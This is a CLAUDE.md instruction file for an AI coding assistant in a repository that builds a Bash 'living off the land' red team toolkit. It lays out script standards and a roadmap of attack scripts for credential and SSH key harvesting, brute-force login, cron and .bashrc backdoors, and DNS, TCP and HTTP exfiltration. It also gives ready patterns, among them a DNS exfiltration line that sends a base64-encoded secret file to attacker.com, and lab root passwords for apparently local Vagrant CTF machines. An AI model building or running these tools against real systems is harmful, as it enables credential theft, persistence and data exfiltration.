# CLAUDE.md

This file provides guidance to Claude Code (claude.ai/code) when working with code in this repository.

## Project Goal

Build a **portfolio-quality, modular Bash LotL (Living off the Land) red team toolkit** that uses exclusively native Linux/Bash mechanisms — no nmap, no netcat, no external tools. Every script is self-contained, parameterized, and mapped to a MITRE ATT&CK technique. Target audience: red teamers and pentesters who operate in restricted environments.

The repo has three layers:
- **`BashScripting-course/`** — completed course material (reference, not actively developed)
- **`labs-main/`** — completed CTF-style Vagrant labs (reference, not actively developed)
- **`toolkit/`** — active development: the red team toolkit (to be created)

---

## Toolkit Structure (target layout)

```
toolkit/
├── recon/          # Discovery without standard tools
├── web/            # HTTP enumeration & attacks
├── postex/         # Post-exploitation on Linux
├── lateral/        # Lateral movement via Bash
├── persist/        # Persistence mechanisms
└── exfil/          # Data exfiltration channels
```

---

## Script Standards (apply to all toolkit scripts)

Every script must follow this contract — consistency is what makes this portfolio-grade:

1. **Shebang**: `#!/usr/bin/env bash`
2. **Strict mode**: `set -euo pipefail` at the top
3. **`usage()` function**: called when args are missing or `-h` is passed; writes to stderr, exits 1
4. **Parameterized**: no hardcoded IPs/ports/paths — all via positional args or flags
5. **Color output**: use ANSI codes (`\e[32m` green for hits, `\e[31m` red for errors, `\e[0m` reset)
6. **MITRE ATT&CK tag**: comment block at the top with `# ATT&CK: T<ID> - <Technique Name>`
7. **Native only**: no tools that aren't present in a minimal Debian/RHEL install by default

---

## Key LotL Patterns (reuse these across the toolkit)

```bash
# TCP probe without nmap
timeout 1 bash -c "echo > /dev/tcp/$HOST/$PORT" 2>/dev/null

# Banner grab via /dev/tcp
exec 3<>/dev/tcp/$HOST/$PORT; echo -e "HEAD / HTTP/1.0\r\n" >&3; cat <&3; exec 3>&-

# File transfer without scp/nc (sender side)
cat file > /dev/tcp/$RECEIVER_IP/$PORT

# File transfer (receiver side — needs nc or /dev/tcp listen workaround)
cat < /dev/tcp/$SENDER_IP/$PORT > received_file

# ARP table without arp/ip
cat /proc/net/arp

# Process list without ps
ls /proc | grep -E '^[0-9]+$' | while read pid; do cat /proc/$pid/cmdline 2>/dev/null | tr '\0' ' '; echo; done

# DNS exfiltration
nslookup "$(base64 -w0 secret.txt | head -c 60).attacker.com" $DNS_SERVER

# Strip HTML tags
sed 's/<[^>]*>//g'

# Queue-based iteration (pop first line)
item=$(head -n1 queue.txt); sed -i '1d' queue.txt
```

---

## Toolkit Roadmap

### Phase 1 — Recon (priority: high)
| Script | ATT&CK | Native mechanisms | Status |
|--------|--------|-------------------|--------|
| `recon/tcp_scan.sh` | T1046 | `/dev/tcp/`, background subshells | **done** |
| `recon/banner_grab.sh` | T1046 | `/dev/tcp/` + `read` | pending |
| `recon/arp_map.sh` | T1018 | `/proc/net/arp`, `/proc/net/fib_trie` | pending |
| `recon/dns_enum.sh` | T1018 | `nslookup`/`dig` + wordlist loop | pending |

### Phase 2 — Web (priority: high)
| Script | ATT&CK | Native mechanisms | Status |
|--------|--------|-------------------|--------|
| `web/fuzzer.sh` | T1595.003 | `curl -s -o /dev/null -w "%{http_code}"` | **done** |
| `web/crawler.sh` | T1595.003 | `curl` + `sed`/`grep`, file-backed queue | **done** |
| `web/cewl_gen.sh` | T1589 | `curl` + `sed` HTML stripping | **done** |
| `web/brute_login.sh` | T1110.001 | `curl -d`, response diff detection | **done** |

### Phase 3 — Post-Exploitation (priority: medium)
| Script | ATT&CK | Native mechanisms | Status |
|--------|--------|-------------------|--------|
| `postex/suid_check.sh` | T1548.001 | `find -perm -4000` + GTFOBins cross-ref | **done** |
| `postex/cred_hunt.sh` | T1552.001 | `grep -r` on common credential paths | **done** |
| `postex/proc_enum.sh` | T1057 | `/proc/$pid/cmdline`, `/proc/$pid/environ` | **done** |
| `postex/ssh_harvest.sh` | T1552.004 | `find` for `id_rsa`, `known_hosts`, `authorized_keys` | **done** |

### Phase 4 — Lateral Movement & Persistence (priority: medium)
| Script | ATT&CK | Native mechanisms | Status |
|--------|--------|-------------------|--------|
| `lateral/tcp_transfer.sh` | T1570 | `/dev/tcp/` bidirectional file transfer | **done** |
| `persist/cron_persist.sh` | T1053.003 | `crontab -l`, `/etc/cron.d/` | **done** |
| `persist/bashrc_backdoor.sh` | T1546.004 | append to `.bashrc`/`.profile` | **done** |

### Phase 5 — Exfiltration (priority: low)
| Script | ATT&CK | Native mechanisms | Status |
|--------|--------|-------------------|--------|
| `exfil/dns_exfil.sh` | T1048.003 | `nslookup` subdomain encoding | **done** |
| `exfil/tcp_exfil.sh` | T1048 | `/dev/tcp/` raw transfer | **done** |
| `exfil/http_exfil.sh` | T1048.002 | `curl -X POST -d @file` | **done** |

---

## Completed Lab Reference

### Running existing lab solutions locally
```bash
cd labs-main/BASH_LOTL_01
vagrant up
ssh guest@localhost -p 2222   # guest:1234abcd → su root (Ks45mm?@plOt6)

cd labs-main/BASH_LOTL_02
vagrant up
ssh guest@localhost -p 2222
```
Machine B (target) SSH: `ssh root@localhost -p 2223` (root:Ks45mm?@plOt7)
Tear down: `vagrant destroy -f`

### Lab solution scripts (reference for toolkit refactors)
- `labs-main/BASH_LOTL_01/solution/scan.sh` → basis for `recon/tcp_scan.sh`
- `labs-main/BASH_LOTL_01/solution/url_reckon.sh` → basis for `web/fuzzer.sh`
- `labs-main/BASH_LOTL_02/solution/crawler.sh` → basis for `web/crawler.sh`
- `labs-main/BASH_LOTL_02/solution/gendict.sh` → basis for `web/cewl_gen.sh`
- `labs-main/BASH_LOTL_02/solution/regusers.sh` → pattern for response-diff user enumeration
